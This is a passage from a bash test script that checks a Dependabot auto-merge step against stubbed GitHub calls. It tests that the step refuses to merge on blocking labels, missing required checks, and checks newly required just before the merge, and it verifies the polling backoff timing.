  fail "#2722: needs-external-review whole budget (rc=$MS_RC) polls=$(wc -l <"$MS/polls") reads=$ner_reads merge.log=$(cat "$MS/merge.log"): $(cat "$MS/comment-writes" 2>/dev/null)"
fi

# Held for the whole budget with a required context still absent: the same
# label-specific comment also lists the check.
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Merge clearance gate" completed success 2 15368
} >"$MS/runs.jsonl"
MS_LABELS=needs-external-review MS_WAIT=1200 MS_POLL=15 run_merge_step
if [ "$MS_RC" -ne 0 ] && ! squash_issued && [ "$(wc -l <"$MS/polls")" -eq 14 ] \
   && grep -Fq 'still carries `needs-external-review` at the end of the 20-minute wait' "$MS/comment-writes" \
   && grep -Fq -- '- Codex P1 unresolved threads (required by the branch rules): absent' "$MS/comment-writes"; then
  pass "#2722: the label-specific comment at the end of the wait also lists the checks still not successful"
else
  fail "#2722: needs-external-review with an absent check (rc=$MS_RC): $(cat "$MS/comment-writes" 2>/dev/null)"
fi
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Codex P1 unresolved threads" completed success 2 15368
  rhc_run_line "Merge clearance gate" completed success 2 15368
} >"$MS/runs.jsonl"

# A label outside the shared predicate does not refuse.
MS_LABELS=dependencies,needs-external-review-later run_merge_step
if [ "$MS_RC" -eq 0 ] && grep -Fq -- "--squash --auto --match-head-commit $MS_HEAD" "$MS/merge.log" && [ ! -f "$MS/comment-writes" ]; then
  pass "#2722: labels outside scripts/lib/blocking-labels.sh do not refuse"
else
  fail "#2722: a non-blocking label refused (rc=$MS_RC): $MS_OUT"
fi

# Wave audit of c5532076: a blocking label added while the final verifier
# pass runs (after the pre-verify label read, before the merge write) is read
# after that pass and refuses; human-hold stops quietly. The clean run above
# measures how many verifier polls precede the write.
MS_LABELS= run_merge_step
clean_polls=$(wc -l <"$MS/polls" | tr -d ' ')
MS_LABEL_ADDED_AT_POLL=$clean_polls MS_ADDED_LABEL=policy-violation run_merge_step
if [ "$MS_RC" -ne 0 ] && ! squash_issued && grep -Fq 'policy-violation' "$MS/comment-writes" 2>/dev/null; then
  pass "wave audit: a blocking label added during the final verifier pass refuses the merge write"
else
  fail "wave audit: label added during the final verify (polls=$clean_polls rc=$MS_RC) merge.log=$(cat "$MS/merge.log"): $MS_OUT"
fi
MS_LABEL_ADDED_AT_POLL=$clean_polls MS_ADDED_LABEL=human-hold run_merge_step
if [ "$MS_RC" -eq 0 ] && ! squash_issued && grep -Fq 'PR carries human-hold' <<<"$MS_OUT"; then
  pass "wave audit: a human-hold added during the final verifier pass stops before the merge write"
else
  fail "wave audit: human-hold added during the final verify (rc=$MS_RC) merge.log=$(cat "$MS/merge.log"): $MS_OUT"
fi

# ---------------------------------------------------------------------------
# #2722 follow-up (b): read budget. A PR whose required context never posts,
# at the production budget and interval (1200 s, 15 s): the backoff gives 14
# polls (0, 15, 45, 105, 225, ... 1065, 1185, 1200 s), naps summing to exactly
# 1200 s, and fewer than 200 reads in all. Counted through the stub, never
# timed.
# ---------------------------------------------------------------------------
{
  rhc_run_line lint completed success 1 15368
  rhc_run_line "Merge clearance gate" completed success 2 15368
} >"$MS/runs.jsonl"
MS_WAIT=1200 MS_POLL=15 run_merge_step
naps=$(paste -sd' ' "$MS/sleeps")
nap_sum=$(awk '{s += $1} END {print s + 0}' "$MS/sleeps")
total_reads=$(($(wc -l <"$MS/gh.log")))
workflow_reads=$(grep -c '^workflow-token|' "$MS/gh.log" || true)
if [ "$MS_RC" -ne 0 ] && ! squash_issued \
   && [ "$(wc -l <"$MS/polls")" -eq 14 ] \
   && [ "$naps" = "15 30 60 120 120 120 120 120 120 120 120 120 15" ] && [ "$nap_sum" -eq 1200 ] \
   && [ "$workflow_reads" -le 200 ] \
   && grep -Fq -- '- Codex P1 unresolved threads (required by the branch rules): absent' "$MS/comment-writes" \
   && grep -Fq 'within the 20-minute wait' "$MS/comment-writes"; then
  pass "#2722: a stuck context costs 14 polls over exactly 1200 s ($workflow_reads GITHUB_TOKEN calls, $total_reads in all), then refuses"
else
  fail "#2722: read budget (rc=$MS_RC) polls=$(wc -l <"$MS/polls") naps='$naps' sum=$nap_sum workflow_reads=$workflow_reads total=$total_reads"
fi

# A context that posts during the backoff is merged on the next poll, and the
# poll the merge acts on is a full read of every required context.
cp "$MS/runs.jsonl" "$MS/runs-green.jsonl"
rhc_run_line "Codex P1 unresolved threads" completed success 2 15368 >>"$MS/runs-green.jsonl"
MS_WAIT=1200 MS_POLL=15 MS_GREEN_AFTER=5 run_merge_step
last_poll=$(awk '/actions\/runs\?head_sha=/{n++} n == 6' "$MS/gh.log")
if [ "$MS_RC" -eq 0 ] && grep -Fxq "author-token|pr merge --squash --auto --match-head-commit $MS_HEAD https://github.com/owner/repo/pull/1" "$MS/merge.log" \
   && [ "$(wc -l <"$MS/polls")" -eq 7 ] && [ "$(paste -sd' ' "$MS/sleeps")" = "15 30 60 120 120" ] \
   && grep -Fq 'check_name=lint' <<<"$last_poll" \
   && grep -Fq 'check_name=Codex P1 unresolved threads' <<<"$last_poll" \
   && grep -Fq 'check_name=Merge clearance gate' <<<"$last_poll" \
   && grep -Fq '/statuses?per_page=100' <<<"$last_poll"; then
  pass "#2722: a context that posts during the backoff merges on the next poll, which re-read every required context"
else
  fail "#2722: late context (rc=$MS_RC) polls=$(wc -l <"$MS/polls") naps=$(paste -sd' ' "$MS/sleeps") merge.log=$(cat "$MS/merge.log")"
fi

# Wave audit of 04d0c824: the wait ends green, but by the merge the branch
# requires a context that was not required when the wait began. The pre-merge
# re-resolution sees it, and nothing merges.
jq -c '.requirements += [{"context":"Newly required","app_id":null}] | .contexts += ["Newly required"]' \
  "$MS/requirements-known.json" >"$MS/requirements-late.json"
MS_REQ_LATE_FILE="$MS/requirements-late.json" MS_GREEN_AFTER=0 MS_WAIT=1200 MS_POLL=15 run_merge_step
if [ "$MS_RC" -ne 0 ] && ! squash_issued && [ "$(wc -l <"$MS/br.log")" -eq 2 ] \
   && grep -Fq 'Immediately before the merge, the required checks on' "$MS/comment-writes" \
   && grep -Fq -- '- Newly required (required by the branch rules): absent' "$MS/comment-writes"; then
  pass "wave audit: a context newly required after the wait is re-resolved before the merge and refuses it"
else
  fail "wave audit: late-required context (rc=$MS_RC) br=$(wc -l <"$MS/br.log") merge.log=$(cat "$MS/merge.log"): $(cat "$MS/comment-writes" 2>/dev/null) $MS_OUT"
fi

echo "test_dependabot_auto_merge_check_wait: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
